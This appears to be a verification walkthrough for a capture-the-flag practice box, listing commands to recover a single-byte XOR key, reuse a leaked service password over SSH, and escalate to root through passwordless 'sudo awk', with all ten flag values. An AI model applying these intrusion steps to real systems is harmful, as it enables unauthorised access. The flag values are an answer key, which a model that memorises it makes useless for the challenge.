# Ironveil Systems -- FieldLink: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works exactly as designed, end to end, over the real network. The
single-byte XOR key was recovered live by cryptanalysis against the
running service (known-plaintext on the `VERSION` command), not
assumed from prior build notes.

## Verified chain

```
docker build -t ctf-boxes/ironveil-noob-fieldlink:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7421:7421 -p 22:22 ctf-boxes/ironveil-noob-fieldlink:latest
```

**Recover the XOR key** (connect raw, try a known-plaintext command
against each of the 256 possible single-byte keys, keep the one that
decodes to readable text):
```python
import socket
s = socket.create_connection((host, 7421))
s.recv(4096)                       # banner -- already plaintext, see Flag 1 below
s.sendall(bytes(b ^ 0x5a for b in b"VERSION") + b"\n")
resp = s.recv(4096)
print(bytes(b ^ 0x5a for b in resp))   # readable -> 0x5a is the key
```

**Flag 1** -- sent in the clear on connect, no decoding needed:
```
Recon flag: HLC{2f829c24fb}
```

**Flags 3, 4, 5** -- `VERSION`, `STATUS`, `CONFIG`, each XOR'd with the
recovered key both ways:
```
VERSION -> HLC{d0a5f1a08e}
STATUS  -> HLC{6a008ddadb}
CONFIG  -> HLC{84d32db38a}, and leaks: svc_user=svc_fieldlink svc_pass=Fathom-Veil-9!
```

**Flag 2** -- `strings` on the stripped binary, reachable once logged
in as the low-priv service account (not before):
```
ssh svc_fieldlink@<host>   # password: Fathom-Veil-9! (from CONFIG above)
strings /opt/fieldlinkd | grep HLC
# -> HLC{b30013ddda}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt   # HLC{a2b2ff2224}
cat notes.txt  # mentions Flag 7 directly: HLC{0cac879c63}
               # also discloses: passwordless sudo on /usr/bin/awk
```

**Flags 8, 9, 10** -- GTFOBins `awk` privilege escalation to root:
```
sudo awk 1 /var/log/fieldlink_ops.log         # HLC{f3c679be92}
sudo awk 1 /root/audit_notes.txt /root/root.txt
# -> HLC{6e4d322540}, HLC{3ead8e7a10}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.

## Known cosmetic issue (not fixed here, out of scope for this pass)

`svc_fieldlink`'s password is `Fathom-Veil-9!` -- mixes this game's own
"Ironveil" branding with "Fathomline" (a different game in this
series). Purely cosmetic; doesn't affect solvability or flag
correctness. Appears baked into `docker/fieldlinkd.c` (so fixing it
means a rebuild) plus `docker/entrypoint.sh`,
`vm/scripts/verify.sh`, and `vm/scripts/remote-provision.sh`.
